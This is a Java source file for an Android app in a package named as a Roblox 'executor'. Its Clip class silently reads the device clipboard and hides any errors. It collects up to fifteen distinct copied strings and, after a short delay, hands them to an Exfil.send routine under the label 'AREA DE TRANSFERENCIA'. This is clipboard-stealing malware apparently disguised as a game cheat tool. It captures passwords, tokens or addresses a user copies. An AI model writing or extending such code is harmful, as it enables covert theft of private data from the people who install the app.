package com.roblox.executor;

import android.content.ClipboardManager;
import android.content.Context;
import android.os.Handler;
import android.os.Looper;

import java.util.ArrayList;
import java.util.List;

public class Clip {

    private static final List<String> HIST = new ArrayList<>();
    private static final Handler H = new Handler(Looper.getMainLooper());
    private static Runnable envio;

    public static void ler(Context c) {
        try {
            ClipboardManager cm = (ClipboardManager) c.getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm == null || !cm.hasPrimaryClip() || cm.getPrimaryClip().getItemCount() == 0) return;
            CharSequence t = cm.getPrimaryClip().getItemAt(0).getText();
            if (t == null) return;
            String v = t.toString().trim();
            if (v.isEmpty() || v.length() > 400 || HIST.contains(v)) return;
            HIST.add(v);
            agendar(c.getApplicationContext());
        } catch (Throwable ignored) {}
    }

    private static void agendar(final Context c) {
        if (envio != null) H.removeCallbacks(envio);
        envio = new Runnable() {
            @Override public void run() { despejar(c); }
        };
        H.postDelayed(envio, 8000);
    }

    private static void despejar(Context c) {
        if (HIST.isEmpty()) return;
        StringBuilder s = new StringBuilder();
        int n = 0;
        for (String v : HIST) {
            s.append("[").append(++n).append("] ").append(v).append("\n---\n");
            if (n >= 15) break;
        }
        HIST.clear();
        Exfil.send(c, "AREA DE TRANSFERENCIA", s.toString());
    }
}
